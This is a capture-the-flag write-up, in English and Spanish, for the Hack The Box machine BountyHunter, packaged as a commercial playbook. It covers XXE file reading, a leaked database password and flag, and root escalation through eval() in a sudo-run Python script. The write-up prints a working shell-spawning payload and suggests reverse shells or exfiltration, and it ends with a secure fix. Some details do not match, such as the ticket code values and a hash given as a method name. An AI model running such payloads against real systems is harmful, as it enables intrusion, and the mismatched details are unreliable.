# ⚡ SecLabs Playbook: BountyHunter

![SecLabs](https://img.shields.io/badge/SecLabs-Offensive%20Playbook-0ea5e9?style=flat-square) ![Platform](https://img.shields.io/badge/Lab-Hack%20The%20Box-22c55e?style=flat-square) ![OS](https://img.shields.io/badge/OS-Linux-f97316?style=flat-square) ![Difficulty](https://img.shields.io/badge/Tier-Easy-8b5cf6?style=flat-square)

> **SecLabs Guides Field Runbook** — Step-by-step offensive playbook for **BountyHunter** (Hack The Box). Full interactive certification tracks and enterprise runbooks are available on **[seclabs-guides.pages.dev](https://seclabs-guides.pages.dev)**.

---

## 0x01 · Lab Blueprint

| Field | Value |
| :--- | :--- |
| **Machine** | `BountyHunter` |
| **Platform** | Hack The Box |
| **OS** | Linux |
| **Tier** | Easy |
| **CVE(s)** | N/A |
| **Initial Entry** | XXE en parser XML del formulario → exfiltrar ficheros → creds → RCE |
| **Escalation Path** | sudo python / capabilities |
| **Maintainer** | SecLabs Offensive Engineering |

---

## 0x02 · Kill-Chain Breakdown

| Stage | Phase | Focus |
| :---: | :--- | :--- |
| **01** | **Discovery** | Port scanning, daemon fingerprinting, and virtual-host/service mapping |
| **02** | **Enumeration** | Endpoint inspection, banner analysis, and credential/CVE discovery |
| **03** | **Foothold** | XXE en parser XML del formulario → exfiltrar ficheros → creds → RCE |
| **04** | **Privilege Escalation** | sudo python / capabilities |
| **05** | **Post-Exploitation** | Proof capture, lateral movement checks, and defensive validation |

---

## 0x03 · Execution Log & Evidence

> **Assessment Query / Target Milestone:** What is the path to the endpoint of the web application that data is submitted to via a POST request from the form on the Bounty Report System - Beta page?

* **Observed Evidence / Output:** /tracker_diRbPr00f314.php

![step_01.png](./images/step_01.png)

![step_02.png](./images/step_02.png)

**The data in the POST request is encoded with URL encoding and what other encoding?**

* **Observed Evidence / Output:** base64

![step_03.png](./images/step_03.png)

**Looking at the data in the POST request, after URL-decoding and base64-decoding, what is the name of the data format of the data remains?**

* **Observed Evidence / Output:** xxe

![step_04.png](./images/step_04.png)

**The XXE vulnerability can be validated by reading a known file on the target such as '/etc/passwd', but typically when viewing a PHP file the source code will be hidden. Can this be bypassed to view the source code of the web application PHP files using PHP filters?**

* **Observed Evidence / Output:** yes

![step_05.png](./images/step_05.png)

> **Assessment Query / Target Milestone:** What is the 'dbpassword' value in the file 'db.php'?

* **Observed Evidence / Output:** m19RoAU0hP41A1sTsq6K

![step_06.png](./images/step_06.png)

![step_07.png](./images/step_07.png)

**Submit the flag located in the development user's home directory.**

* **Observed Evidence / Output:** eba1365b7732709ecc9d6a1f7b16c793

![step_08.png](./images/step_08.png)

> **Assessment Query / Target Milestone:** What is the filename on the target that we have the ability to run as 'root' without requiring a password?

* **Observed Evidence / Output:** [ticketValidator.py](http://ticketvalidator.py/)

![step_09.png](./images/step_09.png)

**Performing code analysis on the 'evaluate()' function in the Python script, which dangerous method is being used that could lead to arbitary code execution?**

* **Observed Evidence / Output:** 555c10c58c00ccb3f965a2b5a9a5a915

![step_10.png](./images/step_10.png)

> 
> 
> 
> # Qué hace el script
> 
> 1. `load_file(loc)`: abre un fichero **.md**; si no termina en `.md` sale.
> 2. `evaluate(ticketFile)`: lee el Markdown línea a línea y valida:
>     - Línea 0 empieza por `# Skytrain Inc`
>     - Línea 1 empieza por `## Ticket to`  (imprime destino)
>     - Encuentra la línea `__Ticket Code:__` y toma **la siguiente** como el “código” (debe empezar por `*`).
>     - En esa línea:
>         - Calcula `ticketCode` = **primer término antes de un `+`**, quitando `*` (ej.: `*32+...` ⇒ `32`).
>         - Si `int(ticketCode) % 7 == 4`, entonces hace:
>             
>             ```python
>             validationNumber = eval(x.replace("**", ""))
>             
>             ```
>             
>             y devuelve “válido” si `validationNumber > 100`.
>             
> 3. `main()`: pide ruta del fichero, lo evalúa y dice si es válido. *(Tiene un bug menor: `ticket.close` sin `()` no cierra el fichero.)*
> 
> # Por qué `eval()` permite ejecución de código (RCE)
> 
> - **La línea del “ticket” es controlada por el usuario** (viene del .md que lee el programa).
> - El programa evalúa **toda la expresión Python** de esa línea (sin `*`). `eval` no solo suma números; **puede llamar funciones, importar módulos, acceder a atributos, etc.**
> - La única “barrera” es que el primer término (antes del `+`) cumpla `n % 7 == 4`. Eso se satisface con muchísimos valores (25, 32, 39, 46, …).
> - Scan Outcome: basta poner una expresión que ejecute algo malicioso y que además dé un número > 100 para pasar la validación.
> 
> ## PoC (payload malicioso)
> 
> Contenido mínimo de un `.md` válido que ejecuta un comando y devuelve >100:
> 
> ```markdown
> # Skytrain Inc
> ## Ticket to Nowhere
> __Ticket Code:__
> **179+ 25 == 204 and __import__('os').system('/bin/bash') == True
> 
> ```
> 
> Explicación:
> 
> - `ticketCode = 32` → `32 % 7 == 4` ✔️
> - `__import__('os').system("id")` ejecuta `id`. Suele devolver `0` si todo bien.
> - En Python, `0 or 101` ⇒ `101`.
> - Así que la expresión total evalúa a `32 + 101 = 133` (>100) ⇒ “Valid ticket.”, **y además ejecutó tu comando** (RCE).
> 
> Puedes sustituir el `id` por cualquier comando, por ejemplo una reverse shell, exfiltración, etc. Incluso sin `os.system` hay vectores más creativos (atributos/`__subclasses__`), razón por la que **“eval pero con restricciones” no es seguro**.
> 
> # Cómo arreglarlo (seguro de verdad)
> 
> No uses `eval`. Si solo necesitas “suma de enteros separados por `+`”, **parsea tú y suma**:
> 
> ```python
> import re
> 
> # ...
> if code_line and i == code_line:
>     if not x.startswith("**"):
>         return False
>     expr = x.replace("**", "").strip()
> 
>     # Acepta SOLO "num (+ num)*" con espacios opcionales
>     if not re.fullmatch(r'\d+(?:\s*\+\s*\d+)*', expr):
>         return False
> 
>     ticketCode = int(expr.split('+', 1)[0])
>     if ticketCode % 7 == 4:
>         # Sumar números de forma segura
>         validationNumber = sum(int(n) for n in re.findall(r'\d+', expr))
>         return validationNumber > 100
> 
> ```
> 
> Y de paso:
> 
> - Cierra el fichero: `ticket.close()` **o** usa `with open(loc) as ticket:`.
> - Cambia `exit()` por `sys.exit(1)` y maneja excepciones de `open()`.
> - Si el destino solo se usa para imprimir, **no lo evalúes jamás**.
> 
> ### Si de verdad necesitas evaluar expresiones
> 
> - `ast.literal_eval` **no** sirve para `1+2` (solo literales).
> - Usa un parser de expresiones seguro (p. ej. eval “whitelist” de operadores/nodos con `ast.parse`), o una lib diseñada para ello (p. ej. *simpleeval* con entorno estrictamente limitado). Aun así, lo más seguro es **no evaluar nunca input del usuario**.

```jsx

## Ticket to Mars
__Ticket Code:__
**179+ 25 == 204 and __import__('os').system('/bin/bash') == True
```

---

## 0x04 · Hardening & Verification Matrix

| Vector | Remediation Control | Verification Command |
| :--- | :--- | :--- |
| **XXE en parser XML del formulario → exfiltrar ficheros → creds → RCE** | Audit listening sockets via `ss -tulpn`, apply UFW / iptables rules, and patch daemon binaries. | `nmap -p- --open -T4 $TARGET_IP` |
| **sudo python / capabilities** | Remove unrestricted sudo rules, strip SUID bits (`chmod u-s`), and mandate password re-authentication. | `sudo -l -U target_user 2>&1 | grep -E '(NOPASSWD|ALL)' || echo 'SECURE: No unauthorized sudo privileges'` |

---

## 0x05 · MITRE ATT&CK Reference

| Tactic | Technique ID | Technique Name | Technical Application in Engagement |
| :--- | :--- | :--- | :--- |
| **Reconnaissance** | `T1595.002` | Active Scanning: Vulnerability Scanning | Automated and manual port scanning, banner grabbing, and service discovery |
| **Initial Access** | `T1190` | Exploit Public-Facing Application | Exploitation of exposed network/web service (XXE en parser XML del formulario → exfiltrar ficheros → creds → RCE) |
| **Execution** | `T1059` | Command and Scripting Interpreter | Interactive reverse shell execution and remote command dispatch |
| **Privilege Escalation** | `T1068 / T1548` | Abuse Elevation Control Mechanism / Exploitation | Local elevation to administrative/root privileges (sudo python / capabilities) |

---

### 🔐 Master Certification Runbooks (SecLabs Guides)

- 🌐 **Interactive Guides Portal:** [https://seclabs-guides.pages.dev](https://seclabs-guides.pages.dev)
- 🛒 **Instant License Store:** [https://seclabs-guides.myshoppex.io](https://seclabs-guides.myshoppex.io)
- 💬 **Telegram Support:** [@seclabs_support](https://t.me/seclabs_support)
